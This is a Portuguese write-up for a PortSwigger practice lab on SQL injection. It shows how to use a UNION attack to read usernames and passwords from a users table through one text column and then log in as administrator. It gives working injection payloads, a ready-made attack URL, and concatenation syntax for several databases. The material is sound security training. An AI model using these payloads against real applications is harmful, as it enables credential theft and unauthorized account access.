# Lab 06 — SQL injection UNION attack, retrieving multiple values in a single column

**Nível:** Practitioner
**URL:** https://portswigger.net/web-security/sql-injection/union-attacks/lab-retrieve-multiple-values-in-single-column
**Categoria:** SQL Injection

## Objetivo
Usar um UNION attack para recuperar usernames e senhas da tabela `users`, concatenando ambos em uma única coluna de texto, e depois fazer login como `administrator`.

## Vulnerabilidade
A query retorna 2 colunas, mas apenas a segunda é compatível com string. A primeira coluna é numérica (inteiro). Isso impede usar o UNION simples com `username, password` diretamente, pois precisaria de duas colunas de texto. A solução é concatenar os dois valores em um único campo de texto.

## Passos para resolver
1. Confirme o número de colunas (são 2):
   ```sql
   ' UNION SELECT NULL,NULL--
   ```
2. Teste qual coluna aceita texto:
   ```sql
   ' UNION SELECT 'a',NULL--    -- deve gerar erro (1ª coluna é int)
   ' UNION SELECT NULL,'a'--    -- deve funcionar (2ª coluna é string)
   ```
3. Para extrair username e senha juntos na coluna 2, use concatenação. O banco usado neste lab é PostgreSQL.
4. Execute o payload principal abaixo.
5. A resposta exibirá as credenciais no formato `administrator~senhaaqui`.
6. Localize `administrator~...` e extraia a senha.
7. Faça login como `administrator` em `/login`.

## Payload
```sql
' UNION SELECT NULL,username||'~'||password FROM users--
```

URL com payload:
```
/filter?category=Gifts'+UNION+SELECT+NULL,username||'~'||password+FROM+users--
```

Separadores alternativos:
```sql
username||'<-->'||password
username||':'||password
username||chr(58)||password   -- usando código ASCII para ':'
```

Concatenação por banco de dados:
| Banco | Payload |
|---|---|
| Oracle/PostgreSQL | `username\|\|'~'\|\|password` |
| Microsoft | `username+'~'+password` |
| MySQL | `CONCAT(username,'~',password)` |

## Por que funciona
- Quando apenas uma coluna de texto está disponível mas são necessários dois campos, a concatenação é a solução.
- O operador `||` no PostgreSQL/Oracle concatena strings.
- O separador `~` (til) garante que seja possível distinguir username de password na string resultante.
- A resposta exibirá as credenciais no formato `administrator~senhaaqui`, `wiener~peter`, `carlos~montoya`.
- Esse cenário é muito comum em ambientes reais onde o schema da aplicação não expõe múltiplas colunas de texto.
